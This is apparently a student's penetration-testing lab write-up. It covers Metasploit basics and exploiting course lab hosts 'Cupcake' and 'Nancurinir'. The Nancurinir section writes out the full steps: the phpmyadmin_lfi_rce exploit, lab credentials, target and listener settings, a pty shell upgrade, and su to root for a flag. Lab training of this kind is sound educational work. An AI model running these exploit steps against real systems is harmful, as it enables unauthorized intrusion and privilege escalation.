## Metasploit Setup
[Metasploit](https://www.kali.org/tools/metasploit-framework/) is a Pen-Testing tool used to make the exploiting of systems easier if the exploit is already known instead of doing everything manually. 

To get started, once Metasploit is downloaded, open a terminal and run the following command:
```
msfconsole
```
Ouput:

![image](https://github.com/seabar24/SEC-335/assets/71162295/58c857bd-8979-420e-8e6b-7d3774cca578)

From here, you have different stages of hacking into a system from reconaissance, exploiting, and payload:
- `auxiliary`: Modules for helping the attacker in various tasks, like port scanning,
version detection or network traffic analysis
- `exploit`: The code that takes advantage of a vulnerability and allows the execution
of the payload, like triggering buffer overflow or bypassing authentication.
- `payload`: The thing that has to be done right after a successful exploit, like
establishing a remote connection, starting a meterpreter session or executing some
shell commands.

There is also `post` and `encoder`:
- `post`: Various programs that can be run after successful exploitation and remote
connection, like collecting passwords, setting up keyloggers or downloading files.
- `encoder`: Programs for performing encryption

Source: [Module 11 - Metasploit Basics](https://github.com/seabar24/SEC-335/blob/Home/Lecture%2011.1%20-%20Metasploit%20Basics.pptx)
## Metasploit Cupcake
You can follow along [here](https://github.com/seabar24/SEC-335/blob/Home/Metasploit%20Framework%20Demo/Metasploit%20Framework%20demonstration.pptx) for the exploit as this is were I got a follow along for exploiting Cupcake using Metasploit. 

Since we already know the exploit for Cupcake, Metasploit makes the process for re-exploiting it easier!

![image](https://github.com/seabar24/SEC-335/assets/71162295/9b6eeb3e-8b4e-4d0c-93e7-ebd8346caed7)

![image](https://github.com/seabar24/SEC-335/assets/71162295/d98693c0-bb3e-47f5-8187-479eaade677f)

## Metasploit Nancurinir

For exploiting Nancurinir, since we already know the password for both phpmyadmin and root, this will be straightforward.

First, we'll be using the following exploit to gain access to through phpmyadmin:
```
use exploit/multi/http/phpmyadmin_lfi_rce
```

Output:

![image](https://github.com/seabar24/SEC-335/assets/71162295/1a7553fb-286c-424d-a034-910e25e35e89)

From here, you can enter the credentials, target IP, and listening host for the exploit running the following commands:
```
set PASSWORD shallnotpass
set RHOSTS 10.0.5.28
set USERNAME gandalf
set LHOST <youripaddr>
```

Afterwards, if you select `options`, you should have the right settings to begin exploiting!

![image](https://github.com/seabar24/SEC-335/assets/71162295/ab797034-243c-4c79-a6a4-cbf0b6b58a93)

To run the exploit, simply run the command `exploit`.

![image](https://github.com/seabar24/SEC-335/assets/71162295/135b589b-bde4-4569-a755-fd76f4e95eec)

Then run a `shell` command to get a proprietary shell. With this, we can run a python command to create a better shell:
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
![image](https://github.com/seabar24/SEC-335/assets/71162295/589cc08f-7eed-49e5-9931-3cfd1de5bff9)

And from here, it's doing a `su gandalf` and entering the root password twice to gain root privileges as well as the root flag:

![image](https://github.com/seabar24/SEC-335/assets/71162295/e1636efb-8f77-4a02-a227-c9e9c54eca4b)

![image](https://github.com/seabar24/SEC-335/assets/71162295/e1568edb-ffd8-445c-ae81-d03fc540483a)

## Reflection

Overall I found Metasploit really fun and easy to work with. It took a little time to adjust to the different mindset of exploiting automatically instead of manually, but once you get it I feel it is a powerful tool for Pen Testing in less time. Though the catch is you need to understand the target to an extent, which can still be applied through their reconnaissance/auxiliary tools as well, though I didn't really explore it as much as using the exploits.  